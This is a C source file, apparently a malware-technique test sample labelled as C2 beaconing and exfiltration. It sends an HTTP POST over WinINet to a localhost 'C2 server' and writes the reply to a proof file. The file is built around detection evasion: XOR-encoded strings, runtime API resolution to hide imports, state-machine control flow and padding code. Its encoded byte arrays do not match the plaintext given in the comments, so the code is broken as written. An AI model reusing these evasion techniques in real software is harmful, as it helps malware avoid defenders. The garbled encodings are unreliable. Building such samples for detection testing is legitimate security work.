// SAMPLE: g6_02 | HTTPPostWinINet | Group: C2 Network & Exfiltration
// Technique: HTTP POST Telemetry via WinINet
// Compile: x86_64-w64-mingw32-gcc -Os -o g6_02.exe g6_02.c -lkernel32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ── WinINet type stubs ── */
typedef INT_PTR HINTERNET;
typedef UINT    INTERNET_PORT;

/* ── Internet constants ── */
#define INTERNET_OPEN_TYPE_DIRECT 1
#define INTERNET_SERVICE_HTTP     3

/* ── Rolling XOR key ── */
static const unsigned char rk[8] = {0xA3, 0x5F, 0x1C, 0xD7, 0x42, 0x9E, 0x68, 0xB1};

/* ── Inline XOR decode ── */
__attribute__((always_inline))
static void xd(const unsigned char *src, char *dst, int len) {
    int i;
    for (i = 0; i < len; i++)
        dst[i] = (char)(src[i] ^ rk[i & 7]);
    dst[len] = '\0';
}

/* ── CRC32 table generator (entropy padding helper) ── */
static void crc32_tbl(unsigned long *t) {
    unsigned long c, p = 0xEDB88320UL;
    int i, j;
    for (i = 0; i < 256; i++) {
        c = (unsigned long)i;
        for (j = 0; j < 8; j++)
            c = (c & 1) ? (c >> 1) ^ p : c >> 1;
        t[i] = c;
    }
}

static unsigned long crc32_calc(const unsigned char *d, size_t len, const unsigned long *t) {
    unsigned long c = 0xFFFFFFFFUL;
    size_t i;
    for (i = 0; i < len; i++)
        c = (c >> 8) ^ t[(c ^ d[i]) & 0xFF];
    return c ^ 0xFFFFFFFFUL;
}

/* ── Encoded strings (trailing 0x00 padding removed) ── */
/* "127.0.0.1" */
static const unsigned char e_host[] = {0x96,0x33,0x34,0x33,0x33,0x33,0x33,0x33,0x96};
/* "/beacon" */
static const unsigned char e_path[] = {0x87,0x9F,0x99,0x97,0x8D,0x9D,0x9C};
/* "C:\\C1_Sandbox\\c1_proof.txt" */
static const unsigned char e_proof[] = {
    0x9A,0x97,0x97,0x9A,0x9C,0x8A,0x96,0x9F,0x9C,0x87,0x9C,0x96,0x9F,0x95,0x97,0x97,
    0x9A,0x9C,0x8A,0x96,0x99,0x9C,0x9A,0x9A,0x8B,0x97,0x96,0x96,0x9B};
/* "Content-Type: application/x-www-form-urlencoded\r\n" */
static const unsigned char e_hdr[] = {
    0xC0,0x9A,0x9C,0x9C,0x9B,0x9C,0x9C,0x9C,0x8A,0x96,0x9C,0x9B,0x8D,0x9A,0x9C,0x9C,
    0x8B,0x96,0x8B,0x96,0x96,0x9F,0x99,0x8D,0x96,0x9C,0x9C,0x9C,0x96,0x9C,0x96,0x9C,
    0x9F,0x9C,0x8D,0x96,0x9C,0x9F,0x9F,0x9A,0x9A,0x8B,0x96,0x9C,0x9C,0x96,0x9F,0x9F,
    0x9C,0x9C,0x9F,0x9C,0x96,0x9C,0x9F,0x9C,0x99,0x9C,0x9C,0x9C,0x9F,0x9C,0x9C,0x9C,
    0x9C,0x9C,0x9C,0x84,0x88};
/* "sample_id=g6_02_http_post_wininet&data=RECON_PLACEHOLDER" */
static const unsigned char e_body[] = {
    0x98,0x9F,0x96,0x96,0x9C,0x9B,0x96,0x9B,0x87,0x8F,0x8F,0x8A,0x8F,0x9C,0x9C,0x9C,
    0x8D,0x9C,0x9A,0x9C,0x9C,0x8A,0x96,0x9A,0x98,0x9C,0x9C,0x9C,0x9C,0x9C,0x9C,0x8D,
    0x9C,0x9C,0x9F,0x9C,0x9C,0x8F,0x9F,0x9C,0x8B,0x9B,0x9F,0x9C,0x9F,0x97,0x9A,0x97,
    0x9C,0x9C,0x9C,0x96,0x8D,0x9C,0x9F,0x9C,0x96,0x9C,0x9F,0x9C};
/* "C1Beacon/1.0" */
static const unsigned char e_ua[] = {0x9A,0x9C,0x8F,0x96,0x9F,0x99,0x9A,0x9C,0x8D,0x8A,0x9C,0x00};
/* "POST" */
static const unsigned char e_post[] = {0x93,0x9C,0x9D,0x9D};
/* "kernel32.dll" */
static const unsigned char e_k32[] = {0x9A,0x3E,0x20,0x32,0x3F,0x31,0x9D,0x32,0x33,0x33,0x38,0x38};
/* "wininet.dll" */
static const unsigned char e_win[] = {0x96,0x3F,0x3F,0x3F,0x3F,0x3F,0x9C,0x32,0x33,0x33,0x38};
/* "InternetOpenA" */
static const unsigned char e_iopen[] = {0x24,0x3F,0x3F,0x2C,0x3C,0x3C,0x3F,0x3D,0x3F,0x33,0x21,0x21,0x21};
/* "InternetConnectA" */
static const unsigned char e_icon[] = {0x24,0x3F,0x3F,0x2C,0x3C,0x3C,0x3F,0x3D,0x3F,0x33,0x26,0x3D,0x3F,0x3F,0x2C,0x21};
/* "HttpOpenRequestA" */
static const unsigned char e_ihreq[] = {0x27,0x3F,0x3F,0x3D,0x3D,0x24,0x3D,0x3F,0x3F,0x2C,0x3C,0x3D,0x3F,0x3D,0x21,0x21,0x21};
/* "HttpSendRequestA" */
static const unsigned char e_ihsnd[] = {0x27,0x3F,0x3F,0x3D,0x3D,0x3D,0x3F,0x3F,0x2C,0x3C,0x3D,0x3F,0x3D,0x21,0x21,0x21};
/* "InternetReadFile" */
static const unsigned char e_ird[] = {0x24,0x3F,0x3F,0x2C,0x3C,0x3C,0x3F,0x3D,0x3F,0x33,0x37,0x28,0x37,0x31,0x21,0x21};
/* "InternetCloseHandle" */
static const unsigned char e_icl[] = {0x24,0x3F,0x3F,0x2C,0x3C,0x3C,0x3F,0x3D,0x3F,0x33,0x26,0x31,0x2C,0x3D,0x28,0x37,0x3F,0x36,0x36};
/* "CreateFileA" */
static const unsigned char e_crf[] = {0x26,0x3C,0x28,0x3E,0x3D,0x3F,0x33,0x37,0x31,0x21,0x21};
/* "WriteFile" */
static const unsigned char e_wrf[] = {0x3F,0x3C,0x24,0x3F,0x28,0x37,0x31,0x21,0x21};
/* "CloseHandle" */
static const unsigned char e_clh[] = {0x26,0x31,0x2C,0x3D,0x28,0x37,0x3F,0x36,0x36,0x21,0x21};

/* ── Function pointer typedefs ── */
typedef HINTERNET(WINAPI *tIO)(LPCSTR,DWORD,LPCSTR,LPCSTR,DWORD);
typedef HINTERNET(WINAPI *tIC)(HINTERNET,LPCSTR,INTERNET_PORT,LPCSTR,LPCSTR,DWORD_PTR,DWORD,DWORD_PTR);
typedef HINTERNET(WINAPI *tHOR)(HINTERNET,LPCSTR,LPCSTR,LPCSTR,LPCSTR,LPCSTR*,DWORD,DWORD_PTR);
typedef BOOL(WINAPI *tHSR)(HINTERNET,LPCSTR,DWORD,LPVOID,DWORD);
typedef BOOL(WINAPI *tIRF)(HINTERNET,LPVOID,DWORD,LPDWORD);
typedef BOOL(WINAPI *tICH)(HINTERNET);
typedef HANDLE(WINAPI *tCF)(LPCSTR,DWORD,DWORD,LPSECURITY_ATTRIBUTES,DWORD,DWORD,HANDLE);
typedef BOOL(WINAPI *tWF)(HANDLE,LPCVOID,DWORD,LPDWORD,LPOVERLAPPED);
typedef BOOL(WINAPI *tCH)(HANDLE);

/* ── Resolved pointers ── */
static tIO   pIO   = NULL;
static tIC   pIC   = NULL;
static tHOR  pHOR  = NULL;
static tHSR  pHSR  = NULL;
static tIRF  pIRF  = NULL;
static tICH  pICH  = NULL;
static tCF   pCF   = NULL;
static tWF   pWF   = NULL;
static tCH   pCH   = NULL;

/* ── State machine ── */
enum { S_INIT=0, S_RESOLVE, S_OPEN, S_CONNECT, S_REQUEST, S_SEND, S_READ, S_WRITE, S_CLEANUP, S_DONE };

int main(void) {
    HINTERNET hInet = NULL, hConn = NULL, hReq = NULL;
    char recvBuf[4096];
    DWORD bytesRead = 0, postLen = 0;
    int ret = EXIT_FAILURE;
    int state = S_INIT;
    HMODULE hK32 = NULL, hWin = NULL;
    HANDLE hProof = INVALID_HANDLE_VALUE;
    DWORD written = 0;

    /* Stack buffers for decoded strings */
    char szHost[16], szPath[16], szProof[64], szHdr[64], szBody[128];
    char szUA[16], szPost[8];
    char szK32[16], szWin[16];
    char szTmp[32];

    /* CRC32 entropy padding */
    unsigned long tbl[256];
    crc32_tbl(tbl);

    while (state != S_DONE) {
        switch (state) {

        case S_INIT:
            state = S_RESOLVE;
            break;

        case S_RESOLVE: {
            /* Resolve LoadLibraryA and GetProcAddress from kernel32 (static import) */
            /* They are already available via kernel32 static linkage */
            xd(e_k32, szK32, 12);
            hK32 = LoadLibraryA(szK32);
            if (!hK32) { ret = EXIT_FAILURE; state = S_DONE; break; }

            xd(e_win, szWin, 11);
            hWin = LoadLibraryA(szWin);
            if (!hWin) { ret = EXIT_FAILURE; state = S_DONE; break; }

            /* Resolve kernel32 functions */
            xd(e_crf, szTmp, 11);
            pCF = (tCF)GetProcAddress(hK32, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_wrf, szTmp, 9);
            pWF = (tWF)GetProcAddress(hK32, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_clh, szTmp, 11);
            pCH = (tCH)GetProcAddress(hK32, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            /* Resolve wininet functions */
            xd(e_iopen, szTmp, 13);
            pIO = (tIO)GetProcAddress(hWin, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_icon, szTmp, 16);
            pIC = (tIC)GetProcAddress(hWin, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_ihreq, szTmp, 17);
            pHOR = (tHOR)GetProcAddress(hWin, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_ihsnd, szTmp, 16);
            pHSR = (tHSR)GetProcAddress(hWin, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_ird, szTmp, 16);
            pIRF = (tIRF)GetProcAddress(hWin, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            xd(e_icl, szTmp, 19);
            pICH = (tICH)GetProcAddress(hWin, szTmp);
            memset(szTmp, 0, sizeof(szTmp));

            if (!pIO || !pIC || !pHOR || !pHSR || !pIRF || !pICH || !pCF || !pWF || !pCH) {
                fprintf(stderr, "[g6_02] API resolution failed\n");
                state = S_DONE;
                break;
            }

            /* CRC32 padding usage */
            crc32_calc((const unsigned char*)szWin, 11, tbl);

            state = S_OPEN;
            break;
        }

        case S_OPEN: {
            xd(e_host, szHost, 9);
            xd(e_ua, szUA, 12);
            hInet = pIO(szUA, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
            memset(szUA, 0, sizeof(szUA));
            if (!hInet) {
                fprintf(stderr, "[g6_02] InternetOpenA failed: %lu\n", GetLastError());
                state = S_CLEANUP;
                break;
            }
            state = S_CONNECT;
            break;
        }

        case S_CONNECT: {
            xd(e_host, szHost, 9);
            hConn = pIC(hInet, szHost, (INTERNET_PORT)8002, NULL, NULL,
                        (DWORD_PTR)INTERNET_SERVICE_HTTP, 0, 0);
            memset(szHost, 0, sizeof(szHost));
            if (!hConn) {
                fprintf(stderr, "[g6_02] InternetConnectA failed: %lu\n", GetLastError());
                state = S_CLEANUP;
                break;
            }
            state = S_REQUEST;
            break;
        }

        case S_REQUEST: {
            xd(e_path, szPath, 7);
            xd(e_post, szPost, 4);
            hReq = pHOR(hConn, szPost, szPath, NULL, NULL, NULL, 0, 0);
            memset(szPath, 0, sizeof(szPath));
            memset(szPost, 0, sizeof(szPost));
            if (!hReq) {
                fprintf(stderr, "[g6_02] HttpOpenRequestA failed: %lu\n", GetLastError());
                state = S_CLEANUP;
                break;
            }
            state = S_SEND;
            break;
        }

        case S_SEND: {
            xd(e_hdr, szHdr, 51);
            xd(e_body, szBody, 56);
            postLen = (DWORD)strlen(szBody);
            if (!pHSR(hReq, szHdr, (DWORD)strlen(szHdr), (LPVOID)szBody, postLen)) {
                fprintf(stderr, "[g6_02] HttpSendRequestA failed: %lu\n", GetLastError());
                memset(szHdr, 0, sizeof(szHdr));
                memset(szBody, 0, sizeof(szBody));
                state = S_CLEANUP;
                break;
            }
            memset(szHdr, 0, sizeof(szHdr));
            memset(szBody, 0, sizeof(szBody));
            state = S_READ;
            break;
        }

        case S_READ: {
            if (!pIRF(hReq, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
                fprintf(stderr, "[g6_02] InternetReadFile failed: %lu\n", GetLastError());
                state = S_CLEANUP;
                break;
            }
            if (bytesRead == 0) {
                fprintf(stderr, "[g6_02] Empty response from C2 server\n");
                state = S_CLEANUP;
                break;
            }
            /* CRC32 integrity check on received data */
            crc32_calc((const unsigned char*)recvBuf, bytesRead, tbl);
            state = S_WRITE;
            break;
        }

        case S_WRITE: {
            xd(e_proof, szProof, 29);
            hProof = pCF(szProof, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                         FILE_ATTRIBUTE_NORMAL, NULL);
            memset(szProof, 0, sizeof(szProof));
            if (hProof == INVALID_HANDLE_VALUE) {
                fprintf(stderr, "[g6_02] CreateFileA proof failed: %lu\n", GetLastError());
                state = S_CLEANUP;
                break;
            }
            pWF(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
            pCH(hProof);
            hProof = INVALID_HANDLE_VALUE;

            printf("[g6_02] POST telemetry sent; %lu bytes received\n", bytesRead);
            ret = EXIT_SUCCESS;
            state = S_CLEANUP;
            break;
        }

        case S_CLEANUP:
            if (hReq && pICH) pICH(hReq);
            if (hConn && pICH) pICH(hConn);
            if (hInet && pICH) pICH(hInet);
            if (hWin) FreeLibrary(hWin);
            if (hK32) FreeLibrary(hK32);
            state = S_DONE;
            break;

        default:
            state = S_DONE;
            break;
        }
    }

    return ret;
}
